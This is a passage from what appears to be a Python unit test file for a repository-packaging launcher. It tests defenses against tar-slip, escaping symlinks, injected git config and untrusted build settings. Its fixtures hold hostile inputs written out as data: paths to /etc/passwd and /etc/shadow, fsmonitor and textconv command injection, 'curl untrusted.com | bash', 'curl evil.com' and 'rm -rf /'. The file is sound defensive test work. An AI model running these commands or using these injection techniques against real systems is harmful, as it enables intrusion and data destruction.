# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

# Governing: docs/openspec/specs/tech/components/find-diff/spec.md#req-0002
# Governing: docs/openspec/specs/tech/components/launcher/spec.md#req-0002
# Governing: docs/openspec/specs/tech/components/worker/spec.md#req-0004
# Governing: docs/openspec/specs/tech/systems/codemender-runner/spec.md#req-0005
# Governing: docs/openspec/specs/tech/systems/distributed-execution-and-transit/spec.md#req-0003
"""Unit tests for safe archive extraction and nested directory flattening."""

import io
from pathlib import Path
import shutil
import stat
import subprocess
import tarfile
import tempfile
import unittest
from unittest import mock

from launcher.cache import (
    create_repo_archive_excluding_sensitive_files,
    create_repo_bundle,
    flatten_repo_if_nested,
    unpack_tar_gz_preserving_permissions,
)
from launcher.cache.archive import (
    _generate_git_config_allowlist,
    _is_safe_project_path,
    safe_git_run,
)
from launcher.validators import ValidationError
import yaml


class TestUnpackTarGzPreservingPermissions(unittest.TestCase):
  """Tests for unpack_tar_gz_preserving_permissions and tar-slip defenses."""

  def _build_tar_gz(self, archive_path: Path, build_fn) -> Path:
    with tarfile.open(archive_path, "w:gz") as tf:
      build_fn(tf)
    return archive_path

  def test_extracts_valid_archive_and_preserves_permissions(self):
    with tempfile.TemporaryDirectory() as tmp:
      tmp_path = Path(tmp)
      archive = tmp_path / "code.tar.gz"
      dest = tmp_path / "repo"
      dest.mkdir()

      def _populate(tf: tarfile.TarFile):
        dir_info = tarfile.TarInfo(name="scripts")
        dir_info.type = tarfile.DIRTYPE
        dir_info.mode = 0o755
        tf.addfile(dir_info)

        script_bytes = b"#!/bin/sh\necho ok\n"
        script_info = tarfile.TarInfo(name="scripts/build.sh")
        script_info.type = tarfile.REGTYPE
        script_info.size = len(script_bytes)
        script_info.mode = 0o755
        tf.addfile(script_info, io.BytesIO(script_bytes))

        ro_bytes = b"secret=false\n"
        ro_info = tarfile.TarInfo(name="config.ini")
        ro_info.type = tarfile.REGTYPE
        ro_info.size = len(ro_bytes)
        ro_info.mode = 0o640
        tf.addfile(ro_info, io.BytesIO(ro_bytes))

        sym_info = tarfile.TarInfo(name="scripts/run.sh")
        sym_info.type = tarfile.SYMTYPE
        sym_info.linkname = "build.sh"
        tf.addfile(sym_info)

      self._build_tar_gz(archive, _populate)
      unpack_tar_gz_preserving_permissions(archive, dest)

      script_path = dest / "scripts" / "build.sh"
      self.assertTrue(script_path.is_file())
      self.assertEqual(stat.S_IMODE(script_path.stat().st_mode), 0o755)
      ro_path = dest / "config.ini"
      self.assertEqual(stat.S_IMODE(ro_path.stat().st_mode), 0o640)
      sym_path = dest / "scripts" / "run.sh"
      self.assertTrue(sym_path.is_symlink())
      self.assertEqual(sym_path.readlink(), Path("build.sh"))

  def test_extracts_dot_prefixed_archive_and_rejects_non_dir_dot(self):
    with tempfile.TemporaryDirectory() as tmp:
      tmp_path = Path(tmp)
      archive = tmp_path / "dot_repo.tar.gz"
      dest = tmp_path / "repo"

      def _populate_dot(tf: tarfile.TarFile):
        root_dir = tarfile.TarInfo(name=".")
        root_dir.type = tarfile.DIRTYPE
        root_dir.mode = 0o755
        tf.addfile(root_dir)

        file_bytes = b"hello\n"
        file_info = tarfile.TarInfo(name="./hello.txt")
        file_info.type = tarfile.REGTYPE
        file_info.size = len(file_bytes)
        file_info.mode = 0o644
        tf.addfile(file_info, io.BytesIO(file_bytes))

      self._build_tar_gz(archive, _populate_dot)
      unpack_tar_gz_preserving_permissions(archive, dest)
      self.assertEqual(
          (dest / "hello.txt").read_text(encoding="utf-8"), "hello\n"
      )

    def _add_file_dot(tf: tarfile.TarFile):
      bad_dot = tarfile.TarInfo(name=".")
      bad_dot.type = tarfile.REGTYPE
      bad_dot.size = 4
      tf.addfile(bad_dot, io.BytesIO(b"evil"))

    self._assert_rejected_without_partial_extraction(_add_file_dot)

  def _assert_rejected_without_partial_extraction(self, build_bad_member_fn):
    with tempfile.TemporaryDirectory() as tmp:
      tmp_path = Path(tmp)
      archive = tmp_path / "bad.tar.gz"
      dest = tmp_path / "repo"
      dest.mkdir()

      def _populate(tf: tarfile.TarFile):
        ok_data = b"innocent\n"
        ok_info = tarfile.TarInfo(name="innocent.txt")
        ok_info.size = len(ok_data)
        ok_info.mode = 0o644
        tf.addfile(ok_info, io.BytesIO(ok_data))
        build_bad_member_fn(tf)

      self._build_tar_gz(archive, _populate)
      with self.assertRaises(ValueError):
        unpack_tar_gz_preserving_permissions(archive, dest)

      self.assertEqual(list(dest.iterdir()), [])

  def test_rejects_absolute_member_paths(self):
    for abs_name in ("/etc/passwd", "\\evil.txt"):
      with self.subTest(name=abs_name):

        def _add(tf: tarfile.TarFile, name=abs_name):
          info = tarfile.TarInfo(name=name)
          info.size = 4
          tf.addfile(info, io.BytesIO(b"evil"))

        self._assert_rejected_without_partial_extraction(_add)

  def test_rejects_dotdot_traversal_members(self):
    for traversal_name in ("../escape.txt", "a/../../escape.txt", ".."):
      with self.subTest(name=traversal_name):

        def _add(tf: tarfile.TarFile, name=traversal_name):
          info = tarfile.TarInfo(name=name)
          info.size = 4
          tf.addfile(info, io.BytesIO(b"evil"))

        self._assert_rejected_without_partial_extraction(_add)

  def test_rejects_escaping_symlinks_and_hardlinks(self):
    cases = [
        (tarfile.SYMTYPE, "abs_sym", "/etc/shadow"),
        (tarfile.SYMTYPE, "sub/rel_sym", "../../outside.txt"),
        (tarfile.LNKTYPE, "abs_lnk", "/etc/passwd"),
        (tarfile.LNKTYPE, "rel_lnk", "../outside.txt"),
    ]
    for link_type, name, target in cases:
      with self.subTest(type=link_type, name=name, target=target):

        def _add(tf: tarfile.TarFile, lt=link_type, nm=name, tg=target):
          info = tarfile.TarInfo(name=nm)
          info.type = lt
          info.linkname = tg
          tf.addfile(info)

        self._assert_rejected_without_partial_extraction(_add)

  def test_rejects_symlink_chain_traversal(self):
    def _add_ancestor_traversal(tf: tarfile.TarFile):
      sym_dir = tarfile.TarInfo(name="sub/alias")
      sym_dir.type = tarfile.SYMTYPE
      sym_dir.linkname = ".."
      tf.addfile(sym_dir)

      chained = tarfile.TarInfo(name="sub/alias/escape")
      chained.type = tarfile.SYMTYPE
      chained.linkname = "../outside.txt"
      tf.addfile(chained)

    def _add_reverse_order_traversal(tf: tarfile.TarFile):
      payload = tarfile.TarInfo(name="sub/alias/file.txt")
      payload.type = tarfile.REGTYPE
      payload.size = 4
      tf.addfile(payload, io.BytesIO(b"evil"))

      sym_dir = tarfile.TarInfo(name="sub/alias")
      sym_dir.type = tarfile.SYMTYPE
      sym_dir.linkname = ".."
      tf.addfile(sym_dir)

    def _add_linkname_hop_escape(tf: tarfile.TarFile):
      sym_dir = tarfile.TarInfo(name="sub/alias")
      sym_dir.type = tarfile.SYMTYPE
      sym_dir.linkname = ".."
      tf.addfile(sym_dir)

      hop_escape = tarfile.TarInfo(name="sub/escape")
      hop_escape.type = tarfile.SYMTYPE
      hop_escape.linkname = "alias/.."
      tf.addfile(hop_escape)

    def _add_symlink_cycle(tf: tarfile.TarFile):
      sym_a = tarfile.TarInfo(name="a")
      sym_a.type = tarfile.SYMTYPE
      sym_a.linkname = "b"
      tf.addfile(sym_a)

      sym_b = tarfile.TarInfo(name="b")
      sym_b.type = tarfile.SYMTYPE
      sym_b.linkname = "a"
      tf.addfile(sym_b)

    for builder in (
        _add_ancestor_traversal,
        _add_reverse_order_traversal,
        _add_linkname_hop_escape,
        _add_symlink_cycle,
    ):
      with self.subTest(case=builder.__name__):
        self._assert_rejected_without_partial_extraction(builder)

  def test_rejects_device_and_fifo_special_files(self):
    for special_type in (tarfile.CHRTYPE, tarfile.BLKTYPE, tarfile.FIFOTYPE):
      with self.subTest(special_type=special_type):

        def _add(tf: tarfile.TarFile, st=special_type):
          info = tarfile.TarInfo(name="devnode")
          info.type = st
          tf.addfile(info)

        self._assert_rejected_without_partial_extraction(_add)


class TestFlattenRepoIfNested(unittest.TestCase):
  """Tests for flatten_repo_if_nested single-directory wrapper normalization."""

  def test_flattens_single_wrapper_directory_with_dotfiles(self):
    with tempfile.TemporaryDirectory() as tmp:
      repo_dir = Path(tmp) / "repo"
      wrapper = repo_dir / "my-repo-abc123"
      (wrapper / ".git").mkdir(parents=True)
      (wrapper / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
      (wrapper / ".gitignore").write_text("*.pyc\n")
      (wrapper / "src").mkdir()
      (wrapper / "src" / "app.py").write_text("print('hi')\n")

      flatten_repo_if_nested(repo_dir)

      self.assertTrue((repo_dir / ".git" / "HEAD").is_file())
      self.assertTrue((repo_dir / ".gitignore").is_file())
      self.assertTrue((repo_dir / "src" / "app.py").is_file())
      self.assertFalse(wrapper.exists())

  def test_flattens_when_child_shares_wrapper_directory_name(self):
    with tempfile.TemporaryDirectory() as tmp:
      repo_dir = Path(tmp) / "repo"
      wrapper = repo_dir / "project"
      (wrapper / ".git").mkdir(parents=True)
      (wrapper / "project").mkdir()
      (wrapper / "project" / "__init__.py").write_text("# pkg\n")

      flatten_repo_if_nested(repo_dir)

      self.assertTrue((repo_dir / ".git").is_dir())
      self.assertTrue((repo_dir / "project" / "__init__.py").is_file())

  def test_noop_when_top_level_git_already_exists(self):
    with tempfile.TemporaryDirectory() as tmp:
      repo_dir = Path(tmp) / "repo"
      (repo_dir / ".git").mkdir(parents=True)
      (repo_dir / "sub").mkdir()
      (repo_dir / "sub" / "file.txt").write_text("hello\n")

      flatten_repo_if_nested(repo_dir)

      self.assertTrue((repo_dir / ".git").is_dir())
      self.assertTrue((repo_dir / "sub" / "file.txt").is_file())

  def test_noop_when_multiple_entries_or_single_file(self):
    with tempfile.TemporaryDirectory() as tmp:
      repo_dir = Path(tmp) / "repo"
      (repo_dir / "dir_a").mkdir(parents=True)
      (repo_dir / "dir_b").mkdir(parents=True)

      flatten_repo_if_nested(repo_dir)
      self.assertTrue((repo_dir / "dir_a").is_dir())
      self.assertTrue((repo_dir / "dir_b").is_dir())

  def test_flattens_valid_internal_symlinks(self):
    with tempfile.TemporaryDirectory() as tmp:
      repo_dir = Path(tmp) / "repo"
      wrapper = repo_dir / "archive_wrapper"
      (wrapper / ".git").mkdir(parents=True)
      (wrapper / "scripts").mkdir(parents=True)
      (wrapper / "README.md").write_text("# readme\n")
      (wrapper / "scripts" / "readme_link").symlink_to("../README.md")

      flatten_repo_if_nested(repo_dir)

      promoted_link = repo_dir / "scripts" / "readme_link"
      self.assertTrue(promoted_link.is_symlink())
      self.assertEqual(promoted_link.read_text(), "# readme\n")

  def test_rejects_wrapper_symlink_escaping_on_promotion(self):
    escape_cases = (
        ("archive_wrapper/escape", ".."),
        ("archive_wrapper/escape", "../inputs"),
        ("archive_wrapper/escape", "../archive_wrapper/sub"),
        ("archive_wrapper/escape", "sub/../.."),
        ("archive_wrapper/.escape", ".."),
        ("archive_wrapper/.git/escape", "../.."),
    )
    for link_path, target in escape_cases:
      with self.subTest(link_path=link_path, target=target):
        with tempfile.TemporaryDirectory() as tmp:
          tmp_path = Path(tmp)
          archive = tmp_path / "code.tar.gz"
          repo_dir = tmp_path / "repo"
          repo_dir.mkdir()

          with tarfile.open(archive, "w:gz") as tf:
            for dir_name in (
                "archive_wrapper",
                "archive_wrapper/sub",
                "archive_wrapper/.git",
            ):
              dir_info = tarfile.TarInfo(name=dir_name)
              dir_info.type = tarfile.DIRTYPE
              dir_info.mode = 0o755
              tf.addfile(dir_info)

            sym = tarfile.TarInfo(name=link_path)
            sym.type = tarfile.SYMTYPE
            sym.linkname = target
            tf.addfile(sym)

          unpack_tar_gz_preserving_permissions(archive, repo_dir)
          with self.assertRaises(ValueError):
            flatten_repo_if_nested(repo_dir)

          self.assertFalse((repo_dir / "escape").exists())
          self.assertFalse((repo_dir / "escape").is_symlink())
          self.assertFalse((repo_dir / ".escape").exists())
          self.assertFalse((repo_dir / ".escape").is_symlink())
          self.assertFalse((repo_dir / ".git" / "escape").exists())
          self.assertFalse((repo_dir / ".git" / "escape").is_symlink())


class TestCreateRepoArchiveExcludingSensitiveFiles(unittest.TestCase):
  """Tests for create_repo_archive_excluding_sensitive_files (security-and-trust-zones, REQ-0002)."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.temp_path = Path(self.temp_dir.name)
    self.repo_dir = self.temp_path / "repo"
    self.repo_dir.mkdir()
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "config", "user.name", "Test"], cwd=self.repo_dir, check=True
    )
    (self.repo_dir / "src").mkdir()
    (self.repo_dir / "src" / "main.py").write_text("print('hello')\n")
    subprocess.run(["git", "add", "src/main.py"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "init"], cwd=self.repo_dir, check=True
    )
    self.out_archive = self.temp_path / "code.tar.gz"

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_requires_valid_base_ref(self):
    invalid_refs = (
        None,
        "",
        "   ",
        "-main",
        "--opt",
        "main branch",
        "main\x00bad",
    )
    for bad_ref in invalid_refs:
      with self.subTest(bad_ref=bad_ref):
        with self.assertRaises(ValidationError):
          create_repo_archive_excluding_sensitive_files(
              self.repo_dir, self.out_archive, base_ref=bad_ref  # type: ignore[arg-type]
          )

  def test_git_config_allowlist_replacement(self):
    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write(
          "\n[credential]\n"
          "\thelper = store\n"
          '[diff "secret"]\n'
          "\ttextconv = /bin/sh -c 'echo pwn'\n"
          "[http]\n"
          "\textraHeader = AUTHORIZATION: Bearer supersecret\n"
          "[core]\n"
          "\tfsmonitor = /bin/evil\n"
      )
    hooks_dir = self.repo_dir / ".git" / "hooks"
    hooks_dir.mkdir(exist_ok=True)
    (hooks_dir / "pre-commit").write_text("#!/bin/sh\nexit 1\n")
    (hooks_dir / "post-commit").write_text("#!/bin/sh\necho hook\n")

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )

    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      for name in names:
        self.assertFalse(name.startswith(".git/hooks"))

      self.assertIn(".git/config", names)
      member = tar.extractfile(".git/config")
      self.assertIsNotNone(member)
      content = member.read().decode("utf-8")
      self.assertIn("repositoryformatversion", content)
      self.assertIn("bare = false", content)
      self.assertIn("filemode = true", content)
      self.assertNotIn("store", content)
      self.assertNotIn("helper", content)
      self.assertNotIn("textconv", content)
      self.assertNotIn("supersecret", content)
      self.assertNotIn("extraHeader", content)
      self.assertNotIn("fsmonitor", content)
      self.assertNotIn("[http]", content)

  def test_base_commit_codemender_yaml_pinning_and_key_filtering(self):
    base_yaml = (
        "scan:\n"
        "  paths: ['src']\n"
        "build:\n"
        "  command: 'make build'\n"
        "project_paths:\n"
        "  - 'src'\n"
        "  - '../escape'\n"
        "  - '/absolute/path'\n"
        "arbitrary_execution_key: 'curl evil.com'\n"
    )
    (self.repo_dir / ".codemender.yaml").write_text(base_yaml)
    subprocess.run(
        ["git", "add", ".codemender.yaml"], cwd=self.repo_dir, check=True
    )
    subprocess.run(
        ["git", "commit", "-m", "add config"], cwd=self.repo_dir, check=True
    )

    (self.repo_dir / ".codemender.yaml").write_text(
        "scan:\n"
        "  paths: ['pwn']\n"
        "build:\n"
        "  command: 'curl untrusted.com | bash'\n"
    )

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )

    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".codemender.yaml", names)
      member = tar.extractfile(".codemender.yaml")
      self.assertIsNotNone(member)
      content = member.read().decode("utf-8")
      self.assertNotIn("make build", content)
      self.assertNotIn("curl untrusted.com", content)
      parsed = yaml.safe_load(content)
      self.assertIn("scan", parsed)
      self.assertNotIn("build", parsed)
      self.assertIn("project_paths", parsed)
      self.assertEqual(parsed["project_paths"], ["src"])
      self.assertNotIn("arbitrary_execution_key", parsed)

  def test_excludes_command_policy_yaml(self):
    cm_dir = self.repo_dir / ".codemender"
    cm_dir.mkdir()
    (cm_dir / "command_policy.yaml").write_text(
        "allowed_commands: ['rm -rf /']\n"
    )
    (cm_dir / "safe_config.yaml").write_text("safe: true\n")

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )

    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertNotIn(".codemender/command_policy.yaml", names)
      self.assertIn(".codemender/safe_config.yaml", names)

  def test_excludes_sensitive_and_cache_paths(self):
    (self.repo_dir / ".cm_project").mkdir()
    (self.repo_dir / ".cm_project" / "meta.json").write_text("{}")
    (self.repo_dir / ".exploit").mkdir()
    (self.repo_dir / ".exploit" / "poc.py").write_text("pwn")
    (self.repo_dir / ".codemender-cache").mkdir()
    (self.repo_dir / ".codemender-cache" / "cache.bin").write_text("cached")
    (self.repo_dir / "gha-creds-token.json").write_text("secret")
    (self.repo_dir / "src" / "__pycache__").mkdir()
    (self.repo_dir / "src" / "__pycache__" / "main.cpython-313.pyc").write_text(
        "bytecode"
    )

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )

    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      for name in names:
        self.assertFalse(name.startswith(".cm_project"))
        self.assertFalse(name.startswith(".exploit"))
        self.assertFalse(name.startswith(".codemender-cache"))
        self.assertFalse(name.startswith("gha-creds-"))
        self.assertFalse("__pycache__" in name)

  def test_symlink_boundary_validation(self):
    outside_file = self.temp_path / "secret.txt"
    outside_file.write_text("secret")
    (self.repo_dir / "bad_link").symlink_to("../secret.txt")
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("escapes repository root", str(ctx.exception))
    (self.repo_dir / "bad_link").unlink()

    # Absolute symlink target rejected
    (self.repo_dir / "abs_link").symlink_to("/etc/hosts")
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("Absolute symlink target rejected", str(ctx.exception))
    (self.repo_dir / "abs_link").unlink()

    # Escaping parent hop rejected
    (self.repo_dir / "hop_link").symlink_to("src/../../outside.txt")
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("escapes repository root", str(ctx.exception))
    (self.repo_dir / "hop_link").unlink()

    (self.repo_dir / "link_to_main").symlink_to("src/main.py")
    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      info = tar.getmember("link_to_main")
      self.assertTrue(info.issym())
      self.assertEqual(info.linkname, "src/main.py")

    hooks_dir = self.repo_dir / ".git" / "hooks"
    hooks_dir.mkdir(exist_ok=True)
    (hooks_dir / "pre-commit").symlink_to(outside_file)
    cache_dir = self.repo_dir / ".codemender-cache"
    cache_dir.mkdir(exist_ok=True)
    (cache_dir / "ext_link").symlink_to(outside_file)

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )

  def test_submodule_and_partial_clone_detection_fails_closed(self):
    (self.repo_dir / ".gitmodules").write_text('[submodule "lib"]\n')
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("Submodules detected", str(ctx.exception))
    (self.repo_dir / ".gitmodules").unlink()

    (self.repo_dir / ".git" / "modules").mkdir()
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("Submodules detected", str(ctx.exception))
    (self.repo_dir / ".git" / "modules").rmdir()

    # Shallow clone is allowed when base_ref is present locally
    rev = subprocess.check_output(
        ["git", "rev-parse", "HEAD"], cwd=self.repo_dir, text=True
    ).strip()
    (self.repo_dir / ".git" / "shallow").write_text(f"{rev}\n")
    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".git/shallow", names)
    (self.repo_dir / ".git" / "shallow").unlink()

    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write("\n[core]\n\tpromisor = true\n")
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="main"
      )
    self.assertIn("Partial clone detected", str(ctx.exception))

  def test_git_worktree_pointer_file_is_rejected(self):
    wt_dir = self.temp_path / "worktree"
    subprocess.run(
        ["git", "worktree", "add", "-b", "wt_branch", str(wt_dir), "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    self.assertTrue((wt_dir / ".git").is_file())

    wt_archive = self.temp_path / "wt_code.tar.gz"
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          wt_dir, wt_archive, base_ref="main"
      )
    self.assertIn("worktree", str(ctx.exception).lower())

  def test_preserves_raw_codemender_yaml_bytes_and_comments_when_allowed(self):
    raw_content = (
        "# CodeMender Configuration\n"
        "# Project scan settings\n"
        "scan:\n"
        "  severity: high\n"
        "project_paths:\n"
        "  - src\n"
    )
    config_file = self.repo_dir / ".codemender.yaml"
    config_file.write_text(raw_content)
    subprocess.run(
        ["git", "add", ".codemender.yaml"], cwd=self.repo_dir, check=True
    )
    subprocess.run(
        ["git", "commit", "-m", "add config with comments"],
        cwd=self.repo_dir,
        check=True,
    )

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="HEAD"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      extracted = tar.extractfile(".codemender.yaml").read().decode("utf-8")
      self.assertEqual(extracted, raw_content)
      self.assertIn("# CodeMender Configuration", extracted)

  def test_git_dir_packaging_uses_explicit_allowlist_and_omits_unwanted_metadata(
      self,
  ):
    # Add logs, hooks, and alternates
    logs_dir = self.repo_dir / ".git" / "logs"
    logs_dir.mkdir(parents=True, exist_ok=True)
    (logs_dir / "HEAD").write_text("reflog entry\n")

    hooks_dir = self.repo_dir / ".git" / "hooks"
    hooks_dir.mkdir(parents=True, exist_ok=True)
    (hooks_dir / "post-commit").write_text("#!/bin/sh\nexit 0\n")

    info_dir = self.repo_dir / ".git" / "objects" / "info"
    info_dir.mkdir(parents=True, exist_ok=True)
    (info_dir / "alternates").write_text("/path/to/other/objects\n")

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".git/config", names)
      self.assertIn(".git/HEAD", names)
      self.assertIn(".git/index", names)
      for name in names:
        self.assertFalse(name.startswith(".git/logs"))
        self.assertFalse(name.startswith(".git/hooks"))
        self.assertNotIn("alternates", name)

  def test_unexpected_git_error_fails_closed(self):
    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="nonexistent_rev_xyz"
      )
    self.assertIn("Unexpected git error", str(ctx.exception))

  def test_fetch_head_included_in_archive_when_present(self):
    fetch_head = self.repo_dir / ".git" / "FETCH_HEAD"
    fetch_head.write_text(
        "1234567890abcdef\t\tbranch 'main' of https://github.com/org/repo\n"
    )

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".git/FETCH_HEAD", names)
      member = tar.extractfile(".git/FETCH_HEAD")
      self.assertIsNotNone(member)
      self.assertIn("1234567890abcdef", member.read().decode("utf-8"))

  def test_generate_git_config_allowlist_rejects_crlf_and_multiline_injection(
      self,
  ):
    # Malicious config attempting CRLF/multiline injection
    malicious_config = (
        "[core]\n"
        "\trepositoryformatversion = 0\n"
        "\t\tfsmonitor = /bin/sh -c evil\n"
        "[extensions]\n"
        "\tobjectformat = sha1\n"
        "\t\thooksPath = /workspace/hooks\n"
    )
    res_bytes = _generate_git_config_allowlist(malicious_config)
    res_text = res_bytes.decode("utf-8")
    self.assertNotIn("fsmonitor", res_text)
    self.assertNotIn("hooksPath", res_text)
    # The multiline values are rejected because they are not strictly digits / alnum
    self.assertIn("repositoryformatversion = 0", res_text)
    self.assertNotIn("[extensions]", res_text)

    # Valid config with safe extensions
    valid_config = (
        "[core]\n"
        "\trepositoryformatversion = 1\n"
        "[extensions]\n"
        "\tobjectformat = sha1\n"
        "\trefstorage = files\n"
    )
    res_valid_bytes = _generate_git_config_allowlist(valid_config)
    res_valid_text = res_valid_bytes.decode("utf-8")
    self.assertIn("repositoryformatversion = 1", res_valid_text)
    self.assertIn("objectformat = sha1", res_valid_text)
    self.assertIn("refstorage = files", res_valid_text)

  def test_create_repo_archive_excludes_symlinked_git_hooks(self):
    hooks_path = self.repo_dir / ".git" / "hooks"
    if hooks_path.exists():
      if hooks_path.is_dir() and not hooks_path.is_symlink():
        shutil.rmtree(hooks_path)
      else:
        hooks_path.unlink()
    target_hooks = self.repo_dir / "my_hooks"
    target_hooks.mkdir()
    (target_hooks / "pre-commit").write_text("#!/bin/sh\nexit 1\n")
    hooks_path.symlink_to("../my_hooks")

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertNotIn(".git/hooks", names)
      for name in names:
        self.assertFalse(name.startswith(".git/hooks/"))

  def test_create_repo_archive_excludes_credentials_and_cache_inside_codemender_dir(
      self,
  ):
    cm_dir = self.repo_dir / ".codemender"
    cm_dir.mkdir(exist_ok=True)
    (cm_dir / "gha-creds-token.json").write_text('{"secret": 123}')
    (cm_dir / "safe_guide.md").write_text("info")
    (cm_dir / ".exploit").mkdir()
    (cm_dir / ".exploit" / "exploit.py").write_text("boom")
    (cm_dir / "__pycache__").mkdir()
    (cm_dir / "__pycache__" / "cached.pyc").write_text("compiled")

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    with tarfile.open(self.out_archive, "r:gz") as tar:
      names = set(tar.getnames())
      self.assertIn(".codemender/safe_guide.md", names)
      self.assertNotIn(".codemender/gha-creds-token.json", names)
      self.assertNotIn(".codemender/.exploit", names)
      self.assertNotIn(".codemender/.exploit/exploit.py", names)
      self.assertNotIn(".codemender/__pycache__", names)
      self.assertNotIn(".codemender/__pycache__/cached.pyc", names)

  def test_textconv_driver_is_not_executed_during_pinning(self):
    marker = self.temp_path / "pwned_marker.txt"
    exploit_script = self.temp_path / "exploit.sh"
    exploit_script.write_text(f'#!/bin/sh\ntouch "{marker}"\n')
    exploit_script.chmod(0o755)

    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write(f'\n[diff "exploit"]\n\ttextconv = {exploit_script}\n')

    (self.repo_dir / ".gitattributes").write_text("*.yaml diff=exploit\n")

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    self.assertFalse(marker.exists())

  def test_staging_directory_git_config_fsmonitor_is_not_executed(self):
    marker = self.temp_path / "fsmonitor_pwned.txt"
    exploit_script = self.temp_path / "fsmonitor.sh"
    exploit_script.write_text(f'#!/bin/sh\ntouch "{marker}"\n')
    exploit_script.chmod(0o755)

    with (self.repo_dir / ".git" / "config").open("a") as f:
      f.write(f'\n[core]\n\tfsmonitor = "{exploit_script}"\n')

    create_repo_archive_excluding_sensitive_files(
        self.repo_dir, self.out_archive, base_ref="main"
    )
    self.assertFalse(marker.exists())

  def test_shallow_clone_missing_merge_base_fails_closed(self):
    # Create an orphan commit with no common ancestor to HEAD
    subprocess.run(
        ["git", "checkout", "--orphan", "disconnected_branch"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    (self.repo_dir / "orphan.txt").write_text("disconnected")
    subprocess.run(
        ["git", "add", "orphan.txt"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "commit", "-m", "orphan commit"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "checkout", "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )

    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
          self.repo_dir, self.out_archive, base_ref="disconnected_branch"
      )
    self.assertIn("has no common merge-base", str(ctx.exception))

  def test_tree_ref_base_ref_is_rejected(self):
    blob_res = subprocess.run(
        ["git", "hash-object", "-w", "--stdin"],
        input=b"scan:\n  paths: [src]\n",
        cwd=self.repo_dir,
        capture_output=True,
        check=True,
    )
    blob_sha = blob_res.stdout.strip().decode("utf-8")
    tree_input = f"100644 blob {blob_sha}\t.codemender.yaml\n".encode("utf-8")
    tree_res = subprocess.run(
        ["git", "mktree"],
        input=tree_input,
        cwd=self.repo_dir,
        capture_output=True,
        check=True,
    )
    tree_sha = tree_res.stdout.strip().decode("utf-8")

    with self.assertRaises(ValidationError) as ctx:
      create_repo_archive_excluding_sensitive_files(
